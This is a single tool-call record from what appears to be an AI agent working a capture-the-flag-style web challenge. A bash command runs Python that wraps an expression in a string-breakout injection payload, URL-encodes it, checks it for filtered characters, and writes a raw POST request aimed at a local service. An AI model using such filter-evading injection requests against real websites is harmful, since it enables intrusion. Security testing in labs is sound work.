# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 python3 - \u003c\u003c'PY'\nexpr = open('/tmp/expr.txt').read()\npayload = '\";' + expr + ';\"'\nopen('/tmp/payload_raw.txt','w').write(payload)\nimport urllib.parse\nbody = 'name=' + urllib.parse.quote(payload, safe='')\nreq = 'POST /page HTTP/1.1\\r\\nHost: 127.0.0.1:32917\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: ' + str(len(body)) + '\\r\\nConnection: close\\r\\n\\r\\n' + body\nopen('/tmp/req.http','w').write(req)\nprint('payload_len:', len(payload))\nprint('body_len:', len(body))\nprint('bad_chars_in_payload:', sorted(set([c for c in payload if c.isalnum() or c in '\u003c\u003e'])))\nprint('req_file_size:', len(req))\nPY","timeout":30},"identifier":"build_payload_request"}
```

